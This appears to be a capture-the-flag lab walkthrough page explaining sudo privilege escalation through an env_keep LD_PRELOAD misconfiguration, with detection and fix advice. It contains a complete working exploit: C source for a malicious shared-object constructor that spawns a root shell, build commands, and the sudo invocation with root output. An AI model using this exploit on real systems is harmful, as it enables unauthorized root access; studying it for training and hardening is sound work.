# C03 · Station C — `env_keep += "LD_PRELOAD"` · ★★☆☆

> **Chapter:** [[Chapter-03-Overview]] · **Next:** [[C03-Station-D-Sudo-Wildcard-Symlink]]
> **Host:** `hollow-dmz-01` (`target-sudo`) · **Target:** `/usr/sbin/rtr-health` (root-owned, 0755, NOT SUID) under NOPASSWD sudo
> **The bug:** `env_keep += "LD_PRELOAD"` forwards your `LD_PRELOAD` into a root, non-SUID command, so the loader runs your `.so` constructor as root before `main()`.

Sudo normally wipes `LD_PRELOAD` (`env_reset`); one sudoers line opts it back in, and because `rtr-health` is non-SUID the loader honors it. Sudo's cousin of [[C01-Station-E-Shared-Object-Hijack]]: same loader mechanism, different trigger.

---

## 1. Exploit — do this first

```bash
labuser1@target-sudo:~$ cat > /tmp/pwn.c <<'EOF'
#include <stdlib.h>
#include <unistd.h>
__attribute__((constructor))
void pwn(void) {
    unsetenv("LD_PRELOAD");   /* mandatory — see §4 */
    setuid(0);
    system("/bin/bash -p");
}
EOF
labuser1@target-sudo:~$ gcc -shared -fPIC /tmp/pwn.c -o /tmp/pwn.so
labuser1@target-sudo:~$ sudo LD_PRELOAD=/tmp/pwn.so /usr/sbin/rtr-health
root@target-sudo:~# id
uid=0(root) gid=0(root) groups=0(root)
root@target-sudo:~# cat /root/flag.txt
R2R{sud0_rules_rules_everything_around_me}
```

| Token | What it does |
|---|---|
| `__attribute__((constructor))` | Runs `pwn()` the instant the `.so` is mapped — before `rtr-health`'s `main()`. |
| `unsetenv("LD_PRELOAD")` | **Mandatory.** Stops child processes re-loading `pwn.so` → recursive forkbomb. |
| `setuid(0)` + `/bin/bash -p` | Nail UID to 0 and spawn a root shell. |
| `gcc -shared -fPIC` | Build a position-independent shared object. |
| `sudo LD_PRELOAD=… rtr-health` | Set the var **on the sudo command line** so `env_keep` forwards it. |

You never see `rtr-health`'s "system OK" — the constructor fires first.

---

## 2. How you find it

```bash
labuser1@target-sudo:~$ sudo -l
Matching Defaults entries for labuser1 on target-sudo:
    env_reset, ..., env_keep+="LD_PRELOAD"
User labuser1 may run the following commands on target-sudo:
    (ALL) NOPASSWD: /usr/sbin/rtr-health
labuser1@target-sudo:~$ ls -la /usr/sbin/rtr-health
-rwxr-xr-x 1 root root ... /usr/sbin/rtr-health         # no 's' → NOT SUID
```

Two lines pair up: `env_keep+="LD_PRELOAD"` forwards the var, and a NOPASSWD, **non-SUID** root binary is where it lands.

---

## 3. Why it works

`env_reset` normally scrubs `LD_PRELOAD`; `env_keep` carries it across the privilege transition. Sudo transitions to root *itself* before `execve`, so the kernel sees no elevation and sets `AT_SECURE=0`. With `AT_SECURE=0` on a non-SUID binary, `ld.so` trusts the environment, maps `/tmp/pwn.so`, and runs its constructor as root before `main()`. (A SUID binary would set `AT_SECURE=1` and the loader would strip `LD_PRELOAD` — which is why this needs a non-SUID target.)

---

## 4. Pitfalls

- **Omitting `unsetenv("LD_PRELOAD")`** → `system()`'s child shell inherits `LD_PRELOAD` → re-loads `pwn.so` → constructor fires again → exponential forkbomb until the OOM killer tears the box down. One line of C prevents it.
- **Need both `-shared` and `-fPIC`** — without them you get a linker error or an unusable object.
- **Set the var on the sudo line**, not `export LD_PRELOAD=…; sudo …`: sudo is SUID, so the kernel strips `LD_PRELOAD` from sudo's *own* env before it starts.
- **Target must be non-SUID** — against a SUID binary `AT_SECURE=1` makes the loader ignore `LD_PRELOAD` and the attack silently fails.
- **Any code-loading var is equivalent:** `LD_LIBRARY_PATH`, `LD_AUDIT`, `PYTHONPATH`, `PERL5LIB`, `RUBYLIB`, `BASH_ENV` in `env_keep` = the same bug.

---

## 5. Detect & fix

- **Detect:** one grep flags every instance — any `env_keep` holding `LD_PRELOAD` / `LD_LIBRARY_PATH` / `LD_AUDIT` / `PYTHONPATH` / `PERL5LIB` / `RUBYLIB` / `BASH_ENV`. The exact regex and the auditd `.so`-from-`/tmp` rule are in [[Blue-Team-Playbook]].
- **Fix:** remove the `env_keep` line from `/etc/sudoers.d/rtr-c-env`. Never add a code-loading var to `env_keep`; if a workflow needs an env var, set it inside a wrapper from a trusted path. See [[Blue-Team-Playbook]].

---

## 6. What you learned

- `env_reset` is the safety net; adding a code-loading var to `env_keep` hands the caller code-exec as root through any non-SUID sudo'd binary.
- `AT_SECURE` is the loader's privilege boundary — set for SUID/caps, **never** for a non-SUID sudo target, because sudo transitions before `execve`.
- `unsetenv` in every `LD_PRELOAD` payload is non-negotiable. Compare the SUID variant: [[C01-Station-E-Shared-Object-Hijack]].

> Next: [[C03-Station-D-Sudo-Wildcard-Symlink]] · Related: [[C01-Station-E-Shared-Object-Hijack]] · [[SUID-Privesc-Reference]] · [[Blue-Team-Playbook]]
